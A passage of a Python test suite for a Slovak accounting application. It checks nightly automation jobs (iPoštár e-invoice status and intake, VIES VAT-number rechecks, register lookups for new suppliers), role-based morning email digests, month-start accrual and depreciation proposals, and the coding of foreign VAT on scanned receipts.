        assert s["staff"].get(u + "/reports/account/311").status_code == 403 and s["staff"].get(u + "/reports/trial-balance").status_code == 403
        assert own.get(u + "/export/account.xlsx?account=311").status_code == 403 and own.get(u + "/reports/t-accounts").status_code == 403      # výstupy kancelárie klient nemá
        assert "has_pdf" not in admin.get(u + "/reports/account/311").json()["rows"][0] and "created_by" in admin.get(u + "/reports/account/311").json()["rows"][0]
        admin.patch(u, json={"client_books": 0})
        assert own.get(u + "/reports/account/311").status_code == 403 and own.get(u + "/reports/trial-balance").status_code == 403
    finally:
        _no_users()


def _main_journal_client():
    from app import main
    return main.JOURNAL_CLIENT


def _jobs_wait(cl=None, seconds=30):
    """Počká, kým beh nočných úloh skončí, a vráti GET /jobs."""
    import time as _t
    for _ in range(seconds * 10):
        j = (cl or C).get("/api/v1/jobs").json()
        if not j["running"]:
            return j
        _t.sleep(0.1)
    raise AssertionError("nočné úlohy neskončili")


def test_jobs_nightly_ipostar_status_and_intake(monkeypatch):
    """Nočné úlohy (automatizácia 1 a 2): stav odoslaných faktúr sa zistí bez stlačenia tlačidla - odmietnutá je ráno označená a v súhrne behu;
    doručené faktúry sú v schránke s návrhom. Firmy bez kľúča sa úloha netýka, chyba jednej firmy nezastaví ostatné, nič sa neodosiela.
    Kedy úlohy bežia: v režime servera o 02:30, inak vypnuté; DENNIK_JOBS = HH:MM alebo off."""
    import datetime as _dt
    from app import ipostar as ip, db, jobs
    srv = _Postar(); monkeypatch.setattr(ip, "request", srv)
    s, us, fv = _postar_firm("Dodávateľ nočný s. r. o.", ico="51000077", dic="2021000077", ic_dph="SK2021000077")
    k = C.post("/api/v1/companies", json={"name": "Odberateľ siete, a. s.", "year": 2026, "vat_payer": 1, "ico": "36123456", "dic": "2020123456", "ic_dph": "SK2020123456"}).json()["id"]; uk = f"/api/v1/c/{k}"
    bad = C.post("/api/v1/companies", json={"name": "Zlý kľúč s. r. o.", "year": 2026, "ico": "51000078", "dic": "2021000078"}).json()["id"]
    try:
        for u in (us, uk, f"/api/v1/c/{bad}"):
            assert C.put(u + "/ipostar", json={"api_key": srv.KEY}).status_code == 200
        a, b = fv(), fv()
        for f in (a, b):
            assert C.post(us + f"/documents/{f['id']}/ipostar", json={}).status_code == 200
        ra, rb = (db.one("SELECT remote_id FROM ipostar_sent WHERE doc_id=?", (f["id"],))["remote_id"] for f in (a, b))
        x = C.get(us + f"/documents/{a['id']}/peppol.xml").content
        srv.box = {"901": x}
        posts = len(srv.posts)

        def hook(method, path, params, data):
            if method == "GET" and path == f"/invoices/{ra}":
                return srv.j(200, {"status": "SENT", "error": None, "mls_status": "RE", "mls_reason": "Nesprávne IČO odberateľa"})
        srv.hook = hook
        real = ip.inbox_ids
        monkeypatch.setattr(ip, "inbox_ids", lambda l, since, pages=100: (_ for _ in ()).throw(ip.PostarError("Neplatný kľúč iPoštár", 401, "UNAUTHORIZED")) if l["company_id"] == bad else real(l, since, pages))
        # ---- kedy
        monkeypatch.delenv("DENNIK_JOBS", raising=False); monkeypatch.delenv("DENNIK_DIGEST", raising=False)
        assert jobs.times() == {"night": None, "digest": None} and jobs.due(_dt.datetime(2026, 12, 25, 3, 0)) == []        # na vlastnom počítači vypnuté
        monkeypatch.setenv("DENNIK_SERVER", "1")
        assert jobs.times()["night"] == "02:30" and "postar_status" in jobs.due(_dt.datetime(2026, 12, 25, 2, 31)) and jobs.due(_dt.datetime(2026, 12, 25, 2, 29)) == []
        monkeypatch.setenv("DENNIK_JOBS", "off"); assert jobs.times()["night"] is None
        monkeypatch.setenv("DENNIK_JOBS", "4:05"); assert jobs.times()["night"] == "04:05"
        monkeypatch.delenv("DENNIK_SERVER", raising=False); monkeypatch.delenv("DENNIK_JOBS", raising=False)
        # ---- beh
        r = C.post("/api/v1/jobs/run", json={"jobs": ["postar_status", "postar_inbox"]}); assert r.status_code == 200 and r.json()["started"] == ["postar_status", "postar_inbox"]
        j = {x["name"]: x for x in _jobs_wait()["jobs"]}
        st, ib = j["postar_status"]["last"], j["postar_inbox"]["last"]
        assert st["summary"]["checked"] == 2 and [x["number"] for x in st["summary"]["rejected"]] == [a["ext_number"]] and st["summary"]["rejected"][0]["company_id"] == s
        assert "Nesprávne IČO" in st["summary"]["rejected"][0]["reason"] and st["ok"] == 1 and st["actor"]
        assert db.one("SELECT status FROM ipostar_sent WHERE doc_id=?", (a["id"],))["status"] == "REJECTED" and db.one("SELECT status FROM ipostar_sent WHERE doc_id=?", (b["id"],))["status"] == "SENT"
        assert db.one("SELECT actor FROM audit WHERE company_id=? AND action='rejected' AND obj_id=?", (s, a["id"]))["actor"] == "program"
        assert ib["summary"]["imported"] == 1 and ib["summary"]["new_docs"][0]["company_id"] == k and ib["ok"] == 0
        assert [p_["company_id"] for p_ in ib["summary"]["problems"]] == [bad] and "Neplatný kľúč" in ib["summary"]["problems"][0]["text"]
        got = C.get(uk + "/documents?status=proposed").json()
        assert len(got) == 1 and got[0]["kind"] == "FP" and got[0]["source"] == "peppol" and got[0]["ext_number"] == a["ext_number"]
        assert len(srv.posts) == posts                                                              # nič sa neodoslalo
        # ---- druhý beh: nič nové, odmietnutá sa už nepýta znova
        calls = len(srv.calls); C.post("/api/v1/jobs/run", json={"jobs": ["postar_status", "postar_inbox"]}); j = {x["name"]: x for x in _jobs_wait()["jobs"]}
        assert j["postar_status"]["last"]["summary"]["checked"] == 1 and j["postar_status"]["last"]["summary"]["rejected"] == [] and j["postar_inbox"]["last"]["summary"]["imported"] == 0
        assert not [c_ for c_ in srv.calls[calls:] if c_[1] == f"/invoices/{ra}"] and len(C.get(uk + "/documents?status=proposed").json()) == 1
        assert db.one("SELECT count(*) AS n FROM job_runs WHERE job='postar_status'")["n"] == 2
    finally:
        _postar_clean(); db.run("DELETE FROM job_runs"); db.commit()


def test_jobs_morning_summary_goes_to_the_office_only_when_there_is_news(monkeypatch, tmp_path):
    """Ranný súhrn (automatizácia 3 a 6): správca dostane odmietnutú faktúru, nový doručený doklad, DPH s blízkym termínom a problém nočnej úlohy;
    účtovník len o svojej firme; klient nič; bez noviniek nikto nič. Nová chyba kontroly obdobia príde až od druhého behu kontrol (prvý nemá s čím
    porovnať). Bez nastavenej pošty sa súhrn neposiela a úloha to povie."""
    import datetime as _dt
    from email import message_from_bytes, policy
    from app import ipostar as ip, db, digest as dg
    out = tmp_path / "posta"
    mails = lambda: [message_from_bytes(p.read_bytes(), policy=policy.default) for p in sorted(out.glob("*.eml"))] if out.exists() else []
    srv = _Postar(); monkeypatch.setattr(ip, "request", srv)
    s, us, fv = _postar_firm("Dodávateľ súhrn s. r. o.", ico="51000088", dic="2021000088", ic_dph="SK2021000088")
    k = C.post("/api/v1/companies", json={"name": "Odberateľ siete, a. s.", "year": 2026, "vat_payer": 1, "vat_period": "M", "ico": "36123456", "dic": "2020123456", "ic_dph": "SK2020123456"}).json()["id"]; uk = f"/api/v1/c/{k}"
    try:
        C.post("/api/v1/users", json={"login": "spravca", "name": "Správca", "password": "dlhe-heslo-1", "email": "spravca@example.sk"})
        admin = client(); assert admin.post("/api/v1/login", json={"login": "spravca", "password": "dlhe-heslo-1"}).status_code == 200
        for lg, role, cid in (("uct", "accountant", k), ("maj", "owner", s)):
            uid = admin.post("/api/v1/users", json={"login": lg, "name": "Osoba " + lg, "password": "heslo-dlhe-123", "email": f"{lg}@example.sk"}).json()["id"]
            assert admin.put(f"/api/v1/users/{uid}/companies/{cid}", json={"role": role}).status_code == 200
        for u in (us, uk):
            assert admin.put(u + "/ipostar", json={"api_key": srv.KEY}).status_code == 200
        a = fv(cl=admin); assert admin.post(us + f"/documents/{a['id']}/ipostar", json={}).status_code == 200
        ra = db.one("SELECT remote_id FROM ipostar_sent WHERE doc_id=?", (a["id"],))["remote_id"]
        srv.box = {"902": admin.get(us + f"/documents/{a['id']}/peppol.xml").content}
        srv.hook = lambda method, path, params, data: srv.j(200, {"status": "SENT", "error": None, "mls_status": "RE", "mls_reason": "Zlé číslo objednávky"}) if method == "GET" and path == f"/invoices/{ra}" else None
        run = lambda *names: (admin.post("/api/v1/jobs/run", json={"jobs": list(names)}), {x["name"]: x["last"] for x in _jobs_wait(admin)["jobs"]})[1]
        # bez pošty
        r = run("postar_status", "postar_inbox", "period_checks", "digest")
        assert r["digest"]["summary"]["sent"] == 0 and "nie je nastavená" in r["digest"]["summary"]["note"] and not mails()
        assert r["postar_status"]["summary"]["rejected"] and r["postar_inbox"]["summary"]["imported"] == 1
        assert r["period_checks"]["ok"] == 1 and r["period_checks"]["summary"]["companies"] >= 1 and not r["period_checks"]["summary"]["problems"], r["period_checks"]
        # s poštou: ten istý deň, tie isté nočné výsledky
        monkeypatch.setenv("DENNIK_MAIL_DIR", str(out)); monkeypatch.setenv("DENNIK_MAIL_FROM", "Portál <portal@example.sk>"); monkeypatch.setenv("DENNIK_URL", "https://portal.example.sk")
        d = run("digest")["digest"]["summary"]
        got = {m["To"]: m for m in mails()}
        assert d["sent"] == 2 and set(got) == {"spravca@example.sk", "uct@example.sk"}, (d, list(got))                 # klient (majiteľ) nedostal nič
        boss, acc = got["spravca@example.sk"].get_content(), got["uct@example.sk"].get_content()
        assert "ranný súhrn" in got["spravca@example.sk"]["Subject"] and "Dobré ráno, Správca" in boss
        assert f"faktúru {a['ext_number']} príjemca ODMIETOL - Zlé číslo objednávky" in boss and "Dodávateľ súhrn" in boss and "nové doručené faktúry z iPoštára: 1" in boss
        assert f"https://portal.example.sk/#{k}/doklady" in boss and "Odmietnuté faktúry, ktoré čakajú na opravu a nové odoslanie: 1" in boss
        assert "nové doručené faktúry z iPoštára: 1" in acc and "ODMIETOL" not in acc and "- Dodávateľ súhrn" not in acc          # účtovník vidí len svoju firmu (dodávateľ je tu len partner dokladu)
        assert "Kontroly obdobia" not in boss                                                                                # prvý beh kontrol: niet s čím porovnať
        # text súhrnu: termín DPH do 7 dní a nová chyba kontroly
        rows = [{"id": 7, "name": "Firma A", "role": "accountant", "waiting": 3, "vat": {"label": "november 2026", "due": "2026-12-28", "ended": True, "state": "sent"}, "checks": ["november 2026: Doklady so základom dane bez riadka dane: 1"]},
                {"id": 8, "name": "Firma B", "role": "accountant", "waiting": 0, "vat": {"label": "december 2026", "due": "2027-01-25", "ended": False, "state": None}}]
        subj, txt = dg.build("Jana", rows, "https://x.sk", _dt.date(2026, 12, 24))
        assert "24. 12. 2026" in subj and "Firma A: DPH za november 2026, termín 28.12.2026 (priznanie je u klienta)" in txt and "Firma B" not in txt
        assert "Kontroly obdobia, ktoré od včera hlásia chybu" in txt and "čakajú na spracovanie: 3, firmy: 1" in txt
        assert "PO TERMÍNE" in dg.build("Jana", rows, "", _dt.date(2026, 12, 29))[1]
        only_vat = [{**rows[0], "checks": None}]
        assert dg.build("Jana", only_vat, "", _dt.date(2026, 12, 22)) is None and dg.build("Jana", only_vat, "", _dt.date(2026, 12, 25))      # termín sám: až 3 dni vopred
        assert dg.build("Jana", [{"id": 9, "name": "Tichá", "role": "accountant", "waiting": 12, "vat": None}], "") is None     # čakajúce doklady samy nie sú dôvod na e-mail
        # ďalší deň bez noviniek: nikto nič (odmietnutá faktúra je stará, nové doklady nie sú)
        db.run("UPDATE job_runs SET day=date(day, '-1 day')")
        locks = db.q("SELECT id, vat_locked_until FROM companies")
        db.run("UPDATE companies SET vat_locked_until=?", (f"{_dt.date.today().year + 1}-12-31",)); db.commit()      # žiadny termín DPH nablízku, nech je deň testu ktorýkoľvek
        n = len(mails()); r = run("postar_status", "postar_inbox", "digest")
        for x in locks:
            db.run("UPDATE companies SET vat_locked_until=? WHERE id=?", (x["vat_locked_until"], x["id"]))
        db.commit()
        assert r["digest"]["summary"] == {"companies": 0, "problems": [], "sent": 0, "nothing_to_report": 2} and len(mails()) == n
        # Moje firmy: značka odmietnutej faktúry
        ov = {x["id"]: x for x in admin.get("/api/v1/overview").json()}
        assert ov[s]["rejected"] == 1 and ov[k]["rejected"] == 0
    finally:
        _postar_clean(); _no_users(); db.run("DELETE FROM job_runs"); db.commit()


def test_jobs_month_start_prepares_proposals_only(monkeypatch):
    """Mesačný beh (automatizácia 4): predpisy zo zmlúv a odpisy do konca minulého mesiaca vzniknú ako návrhy, nič sa neschváli; druhý beh
    nič nepridá; zmazaný návrh sa pripraví znova; zamknuté obdobie sa preskočí; v rannom súhrne je riadok o mesačných návrhoch."""
    import datetime as _dt
    from app import db, digest as dg
    last = _dt.date.today().replace(day=1) - _dt.timedelta(days=1)          # posledný deň minulého mesiaca
    y, m = last.year, last.month
    cid = C.post("/api/v1/companies", json={"name": "Mesačný beh s. r. o.", "vat_payer": 0, "year": y}).json()["id"]; V = f"/api/v1/c/{cid}"
    try:
        par = C.post(V + "/partners", json={"name": "Poisťovňa mesačná, a. s."}).json()["id"]
        assert C.post(V + "/entries", json={"date": f"{y}-01-02", "md": "022", "d": "221", "amount": 2400, "text": "stroj"}).status_code == 200
        a = C.post(V + "/assets", json={"name": "Stroj", "account": "022", "date_in": f"{y}-01-02", "cost": 2400, "acc_months": 24, "tax_group": 2}); assert a.status_code == 200, a.text
        s = C.post(V + "/schedules", json={"kind": "accrual", "name": "Poistenie", "partner_id": par, "params": {"first_due": f"{y}-01-31", "n": 12, "total": 1200, "cost_account": "548", "accrual_account": "381"}})
        assert s.status_code == 200, s.text
        run = lambda: (C.post("/api/v1/jobs/run", json={"jobs": ["month_start"]}), next(x["last"] for x in _jobs_wait()["jobs"] if x["name"] == "month_start"))[1]
        r = run(); mine = [x for x in r["summary"]["month_docs"] if x["company_id"] == cid]
        assert r["ok"] == 1 and not [p for p in r["summary"]["problems"] if p["company_id"] == cid], r
        assert len(mine) == 2 * m, (m, mine)                                  # za každý skončený mesiac roka jeden predpis a jeden doklad odpisov
        docs = C.get(V + "/documents?status=proposed").json()
        assert len(docs) == 2 * m and {d["source"] for d in docs} == {"schedule", "asset"}
        tb = {x["account"]: x for x in C.get(V + "/reports/trial-balance").json()["rows"]}
        assert "551" not in tb and "548" not in tb                            # nič nie je zaúčtované
        assert C.get("/api/v1/jobs").json()["jobs"][[x["name"] for x in C.get("/api/v1/jobs").json()["jobs"]].index("month_start")]["monthly"] is True
        # druhý beh v tom istom mesiaci nepridá nič
        r = run(); assert not [x for x in r["summary"].get("month_docs", []) if x["company_id"] == cid]
        # zmazaný návrh sa vráti
        dep = next(d for d in docs if d["source"] == "asset")
        assert C.delete(V + f"/documents/{dep['id']}").status_code == 200
        r = run(); again = [x for x in r["summary"]["month_docs"] if x["company_id"] == cid]
        assert len(again) == 1 and "Odpisy" in again[0]["text"]
        # schválenie tlačidlom Uzávierka mesiaca berie tieto návrhy
        cm = C.post(V + f"/close-month?period={y}-{m:02d}").json()
        assert len(cm["posted"]) == 2 * m, cm
        tb = {x["account"]: x for x in C.get(V + "/reports/trial-balance").json()["rows"]}
        assert round(tb["551"]["ks"], 2) == 100.0 * m and round(tb["548"]["ks"], 2) == 100.0 * m
        # ranný súhrn: riadok o mesačných návrhoch
        txt = dg.build("Jana", [{"id": cid, "name": "Mesačný beh s. r. o.", "role": "accountant", "waiting": 0, "vat": None, "month_docs": mine}], "")[1]
        assert f"mesačné návrhy na schválenie (predpisy zo zmlúv, odpisy): {2 * m}" in txt
        # zamknuté obdobie: beh sa firmy nedotkne
        c2 = C.post("/api/v1/companies", json={"name": "Zamknutá mesačná s. r. o.", "vat_payer": 0, "year": y}).json()["id"]; W = f"/api/v1/c/{c2}"
        C.post(W + "/entries", json={"date": f"{y}-01-02", "md": "022", "d": "221", "amount": 2400, "text": "stroj"})
        assert C.post(W + "/assets", json={"name": "Stroj", "account": "022", "date_in": f"{y}-01-02", "cost": 2400, "acc_months": 24, "tax_group": 2}).status_code == 200
        assert C.patch(W, json={"locked_until": last.isoformat()}).status_code == 200
        r = run(); assert not [x for x in r["summary"].get("month_docs", []) + r["summary"]["problems"] if x["company_id"] == c2], r
        assert not C.get(W + "/documents?status=proposed").json()
    finally:
        db.run("DELETE FROM job_runs"); db.commit()


def test_jobs_vies_recheck_flags_a_number_that_stopped_being_valid(monkeypatch):
    """Nočné overenie IČ DPH (automatizácia 5): pýta sa len na partnerov s pohybom za posledný polrok, ktorých overenie chýba alebo je staršie ako
    30 dní; to isté číslo pri dvoch firmách sa pýta raz; číslo, ktoré prestalo platiť, je vo výsledku (a v súhrne); bez odpovede sa nič neprepíše;
    nočný strop odloží zvyšok."""
    import datetime as _dt
    from app import db, registers as rg, main as mn, digest as dg
    today = _dt.date.today(); y = today.year
    asked = []
    answers = {"DE111111111": True, "CZ22222222": False, "AT333": None}

    def fake(vat):
        v = answers.get(vat, True)                                          # čísla iných firiem v databáze testov: platné
        if vat in answers:
            asked.append(vat)
        return {"valid": v, "name": "Meno z VIES" if v else None, "address": None, "checked": today.isoformat() + "T02:30:00.000Z", "error": None if v is not None else "VIES nedostupný: test", "vat": vat}
    monkeypatch.setattr(rg, "vies", fake); monkeypatch.setattr(mn, "VIES_PAUSE", 0)
    monkeypatch.delenv("DENNIK_REGISTERS")
    ids = []
    try:
        for name in ("VIES jedna s. r. o.", "VIES dva s. r. o."):
            cid = C.post("/api/v1/companies", json={"name": name, "vat_payer": 1, "year": y, "ic_dph": "SK2020999991"}).json()["id"]; ids.append(cid); V = f"/api/v1/c/{cid}"
            ps = {k: C.post(V + "/partners", json={"name": "Partner " + k, "ic_dph": k}).json()["id"] for k in ("DE111111111", "CZ22222222", "AT333", "FR44444444444")}
            for k in ("DE111111111", "CZ22222222", "AT333"):                # FR nemá žiadny pohyb: nepýta sa
                assert C.post(V + "/entries", json={"date": today.isoformat(), "md": "518", "d": "321", "amount": 10, "text": "t", "partner_id": ps[k]}).status_code == 200
            db.run("UPDATE partners SET vies_valid=1, vies_checked=? WHERE id=?", ((today - _dt.timedelta(days=40)).isoformat(), ps["CZ22222222"]))      # kedysi platné
        db.run("UPDATE partners SET vies_valid=1, vies_checked=? WHERE company_id=? AND ic_dph='DE111111111'", ((today - _dt.timedelta(days=5)).isoformat(), ids[1])); db.commit()   # čerstvé: nepýta sa
        mn._vies_run.update(day=None)
        run = lambda: (C.post("/api/v1/jobs/run", json={"jobs": ["vies"]}), next(x["last"] for x in _jobs_wait()["jobs"] if x["name"] == "vies"))[1]
        r = run(); sm = r["summary"]
        assert sorted(asked) == ["AT333", "AT333", "CZ22222222", "DE111111111"], asked          # DE a CZ raz za obe firmy, číslo bez odpovede sa skúsi pri každej
        mine = lambda key: len([x for x in sm[key] if x["company_id"] in ids])
        assert sm["unknown"] == 2 and sm["postponed"] == 0 and r["ok"] == 1, sm
        assert sorted((x["company_id"], x["ic_dph"]) for x in sm["lost"] if x["company_id"] in ids) == [(ids[0], "CZ22222222"), (ids[1], "CZ22222222")]
        rows = {(p["company_id"], p["ic_dph"]): p for p in db.q(f"SELECT * FROM partners WHERE company_id IN ({ids[0]},{ids[1]})")}
        assert rows[(ids[0], "DE111111111")]["vies_valid"] == 1 and rows[(ids[0], "DE111111111")]["vies_name"] == "Meno z VIES"
        assert rows[(ids[0], "CZ22222222")]["vies_valid"] == 0 and rows[(ids[0], "AT333")]["vies_valid"] is None and rows[(ids[0], "FR44444444444")]["vies_checked"] is None
        assert db.one("SELECT actor FROM audit WHERE company_id=? AND action='vies' AND obj_id=?", (ids[0], rows[(ids[0], "CZ22222222")]["id"]))["actor"] == "program"
        txt = dg.build("Jana", [{"id": ids[0], "name": "VIES jedna s. r. o.", "role": "accountant", "waiting": 0, "vat": None, "vies_lost": [x for x in sm["lost"] if x["company_id"] == ids[0]]}], "")[1]
        assert "IČ DPH CZ22222222 partnera Partner CZ22222222 VIES už NEPOTVRDZUJE" in txt
        # druhá noc: overené sú čerstvé, pýta sa už len číslo bez odpovede; neplatné sa znova nehlási
        asked.clear(); mn._vies_run.update(day=None); r = run()
        assert sorted(asked) == ["AT333", "AT333"] and r["summary"]["lost"] == [] and r["summary"]["checked"] == 0, (asked, r["summary"])
        # nočný strop: zvyšok sa odloží
        db.run(f"UPDATE partners SET vies_checked=NULL WHERE company_id IN ({ids[0]},{ids[1]})"); db.commit()
        monkeypatch.setattr(mn, "VIES_NIGHT", 1); asked.clear(); mn._vies_run.update(day=None); r = run()
        assert len(asked) <= 1 and r["summary"]["postponed"] >= 4, (asked, r["summary"])
    finally:
        db.run("DELETE FROM job_runs"); db.commit()


def test_new_supplier_from_a_read_document_comes_from_the_registers(monkeypatch, tmp_path):
    """Partner z prečítaného dokladu (automatizácia 7): nový slovenský dodávateľ s IČO dostane názov, sídlo, DIČ a IČ DPH z registrov (aj keď sa
    názov z dokladu neprečítal), z dokladu len to, čo registre nemajú; rozdiel oproti dokladu je v poznámke; známy partner sa registrov nepýta;
    vypnuté registre alebo výpadok = ako doteraz."""
    import importlib.util
    from app import db, registers as rg
    spec = importlib.util.spec_from_file_location("ai_samples", ROOT / "tools" / "ai_samples.py")
    smp = importlib.util.module_from_spec(spec); spec.loader.exec_module(smp); smp.build(tmp_path)
    pdf = (tmp_path / "faktura_operator_2026-12b.pdf").read_bytes()
    calls = []
    reg = {"ico": "99000002", "name": "Vzorový operátor, akciová spoločnosť", "street": "Registrová 1", "zip": "81101", "city": "Bratislava", "country": "SK",
           "dic": "2099000002", "ic_dph": "SK2099000002", "vat": "valid", "vies_checked": "2026-12-24", "vies_name": "VZOROVY OPERATOR",
           "sources": ["RPO ŠÚ SR", "Register účtovných závierok", "VIES"], "notes": []}
    answer = {"v": reg}
    monkeypatch.setattr(rg, "by_ico", lambda ico, wait_s=None: (calls.append((ico, wait_s)), dict(answer["v"]))[1])
    monkeypatch.setattr(rg, "_cache", {}); monkeypatch.setattr(rg, "_down_until", 0.0)

    def firm(name):
        cid = C.post("/api/v1/companies", json={"name": name, "year": 2026, "vat_payer": 1, "ico": "99999999", "dic": "2099999999", "ic_dph": "SK2099999999"}).json()["id"]
        return f"/api/v1/c/{cid}"

    def read(V):
        up = C.post(V + "/inbox?filename=faktura_operator_2026-12b.pdf&kind=FP", content=pdf).json()
        r = C.post(V + f"/documents/{up['id']}/read?wait=1").json()["documents"][0]
        return C.get(V + f"/documents/{r['id']}").json()
    part = lambda V: db.q("SELECT * FROM partners WHERE company_id=? AND ico='99000002'", (int(V.rsplit("/", 1)[1]),))
    # 1. registre vypnuté (ako v ostatných testoch): partner z dokladu
    A = firm("DEMO Ateliér s. r. o."); d = read(A)
    assert d["partner"] is None and not calls and "názov sa nepodarilo prečítať" in d["ai_note"], (d["ai_note"], d["status"])      # program bez modelu prečíta IČO, názov nie
    # 2. registre zapnuté, nový partner: údaje z registrov, účet z dokladu, rozdiel názvu v poznámke, overenie VIES uložené
    monkeypatch.delenv("DENNIK_REGISTERS")
    B = firm("DEMO Ateliér s. r. o."); d = read(B); p = part(B)
    assert calls == [("99000002", 6.0)] and len(p) == 1, (calls, p)
    assert d["partner"] == "Vzorový operátor, akciová spoločnosť" and d["status"] == "proposed" and d["total"] == 98.4
    assert (p[0]["street"], p[0]["zip"], p[0]["city"], p[0]["dic"], p[0]["ic_dph"], p[0]["vies_valid"]) == ("Registrová 1", "81101", "Bratislava", "2099000002", "SK2099000002", 1)
    assert "nový partner Vzorový operátor, akciová spoločnosť je založený podľa registrov (RPO ŠÚ SR, Register účtovných závierok, VIES)" in d["ai_note"] and "názov sa nepodarilo prečítať" not in d["ai_note"]
    assert db.one("SELECT detail FROM audit WHERE action='create' AND obj='partner' AND obj_id=?", (p[0]["id"],))
    # 3. ten istý dodávateľ druhýkrát: partner je známy, registrov sa nepýta
    C.delete(B + f"/documents/{d['id']}"); d = read(B)
    assert len(calls) == 1 and d["partner"] == "Vzorový operátor, akciová spoločnosť" and "registrov" not in d["ai_note"]
    # 4. VIES číslo z dokladu nepozná: ostáva z dokladu s upozornením
    answer["v"] = {**reg, "ic_dph": None, "vat": "none", "sources": ["RPO ŠÚ SR", "Register účtovných závierok"]}
    E = firm("DEMO Ateliér s. r. o."); d = read(E); p = part(E)
    assert p[0]["ic_dph"] == "SK2099000002" and p[0]["vies_valid"] is None and "IČ DPH SK2099000002 z dokladu VIES nepozná" in d["ai_note"]
    # 5. registre neodpovedajú: partner z dokladu, ďalších 10 minút sa čítanie nepýta
    answer["v"] = {"error": "Register právnických osôb nedostupný: test"}
    F = firm("DEMO Ateliér s. r. o."); n = len(calls); d = read(F)
    assert len(calls) == n + 1 and d["partner"] is None and "registrov" not in d["ai_note"]
    G = firm("DEMO Ateliér s. r. o."); d = read(G)
    assert len(calls) == n + 1 and d["partner"] is None
    # 6. názov prečítaný inak než v registri (model): rozdiel je v poznámke, účet a e-mail z dokladu ostávajú
    from app import intake
    fl = []; cid = int(G.rsplit("/", 1)[1])
    pid = intake._partner_from_register(cid, {"name": "Vzorový operátor, a. s.", "ico": "99000002", "ic_dph": "SK2099000009", "iban": "SK5111000000002600000002", "email": "fakturacia@example.sk"}, reg, fl)
    row = db.one("SELECT * FROM partners WHERE id=?", (pid,)); db.commit()
    assert (row["name"], row["iban"], row["email"], row["ic_dph"]) == ("Vzorový operátor, akciová spoločnosť", "SK5111000000002600000002", "fakturacia@example.sk", "SK2099000002")
    assert "na doklade je IČ DPH SK2099000009, VIES potvrdil SK2099000002" in fl[0] and "na doklade je názov Vzorový operátor, a. s." in fl[0]


def test_foreign_vat_on_a_read_document_is_never_slovak_input_vat(monkeypatch):
    """Skúška poškodených dokladov: doklad s daňou iného štátu nedostane tuzemský kód (N21 neexistuje a doklad sa
    stratil, N19B dalo odpočet nemeckej dane): z členského štátu REF (daň v náklade a v knihe vrátenia), mimo EÚ N0 celou sumou; kód, ktorý
    v číselníku nie je, zápis nezhodí; daň sa berie z dokladu, nie základ x sadzba."""
    from app import ai, db, ledger
    cid = C.post("/api/v1/companies", json={"name": "Zahraničné bloky s. r. o.", "year": 2026, "vat_payer": 1, "ico": "53999001", "dic": "2121999001", "ic_dph": "SK2121999001"}).json()["id"]; V = f"/api/v1/c/{cid}"
    company = db.one("SELECT * FROM companies WHERE id=?", (cid,))
    P = lambda name, **kw: C.post(V + "/partners", json={"name": name, **kw}).json()["id"]
    cz, de, ch, sk = P("Benzina CZ", country="CZ"), P("Tankstelle DE", country="DE"), P("Migros CH", country="CH"), P("Domáci s. r. o.", country="SK", ic_dph="SK2020111222")

    def prop(pid, lines, **meta):
        doc = {"id": 0, "kind": "FP", "partner_id": pid, "ext_number": "B-1", "date_issue": "2026-12-04", "date_tax": "2026-12-04", "text": "nákup",
               "total": round(sum(l["base"] + (l.get("vat") or 0) for l in lines), 2), "meta": {"lines": lines, **meta}}
        pr = ai.propose(cid, doc, use_model=False)
        return pr, ledger.build_invoice_entries(company, {**doc, "number": "FP-X", "vs": "1"}, pr["lines"])
    # 1. český blok 21 %: REF, žiadna 343, daň na nákladovom účte so štátom a základom
    pr, ents = prop(cz, [{"name": "Nafta", "base": 100.0, "rate": 21, "vat": 21.0}], simplified=True)
    assert pr["lines"][0]["vat_code"] == "REF" and pr["lines"][0]["country"] == "CZ" and "daň štátu CZ" in pr["note"] and "POZOR" in pr["note"], pr
    assert not any("343" in (e["md"], e["d"]) for e in ents) and [(e["amount"], e.get("vat_code"), e.get("vat_country")) for e in ents] == [(100.0, None, None), (21.0, "REF", "CZ")], ents
    # 2. nemecký blok 19 %: nie N19B
    pr, ents = prop(de, [{"name": "Diesel", "base": 100.0, "rate": 19, "vat": 19.0}], simplified=True)
    assert pr["lines"][0]["vat_code"] == "REF" and not any("343" in (e["md"], e["d"]) for e in ents), pr
    # ... ani keď má partner v histórii tuzemský kód 19 %
    assert C.post(V + "/entries", json={"date": "2026-11-02", "md": "501", "d": "321", "amount": 50, "vat_code": "N19", "partner_id": de, "ref": "H1", "text": "staré"}).status_code == 200
    pr, ents = prop(de, [{"name": "Diesel", "base": 100.0, "rate": 19, "vat": 19.0}])
    assert pr["lines"][0]["vat_code"] == "REF" and pr["lines"][0]["account"] == "501", pr
    # 3. mimo EÚ: N0 celou sumou
    pr, ents = prop(ch, [{"name": "Obed", "base": 100.0, "rate": 8.1, "vat": 8.1}])
    assert (pr["lines"][0]["vat_code"], pr["lines"][0]["base"], pr["lines"][0]["vat"]) == ("N0", 108.1, None) and "mimo EÚ" in pr["note"] and round(sum(e["amount"] for e in ents), 2) == 108.1, pr
    # 4. štát len z predpony IČ DPH na doklade (partner bez štátu)
    nn = P("Bez štátu")
    pr, _ = prop(nn, [{"name": "Tovar", "base": 10.0, "rate": 21, "vat": 2.1}], supplier={"ic_dph": "CZ12345678"})
    assert pr["lines"][0]["vat_code"] == "REF" and pr["lines"][0]["country"] == "CZ"
    # 5. tuzemský dodávateľ so sadzbou bez kódu (N21): doklad sa nestratí, celá suma bez odpočtu a upozornenie
    pr, ents = prop(sk, [{"name": "Čudná sadzba", "base": 100.0, "rate": 21, "vat": 21.0}])
    assert (pr["lines"][0]["vat_code"], pr["lines"][0]["base"]) == ("N0", 121.0) and "nemá v číselníku kód DPH" in pr["note"] and len(ents) == 1, pr
    # 6. čo sa nemení: tuzemsko 23 % (blok B.3), prenos z EÚ bez dane na doklade
    pr, ents = prop(sk, [{"name": "Papier", "base": 15.37, "rate": 23, "vat": 3.53}], simplified=True)
    assert pr["lines"][0]["vat_code"] == "N23B" and [e["amount"] for e in ents] == [15.37, 3.53] and "POZOR" not in pr["note"], (pr, ents)
    pr, _ = prop(de, [{"name": "Licencia", "base": 200.0, "rate": 0, "tax_category": "K"}])
    assert pr["lines"][0]["vat_code"].startswith("NEU"), pr
    # 7. návrh modelu: tuzemský kód pri nemeckom doklade sa opraví, daň sa prenesie z dokladu (nie základ x sadzba)
    monkeypatch.setattr(ai.engine, "allowed", lambda c: True)
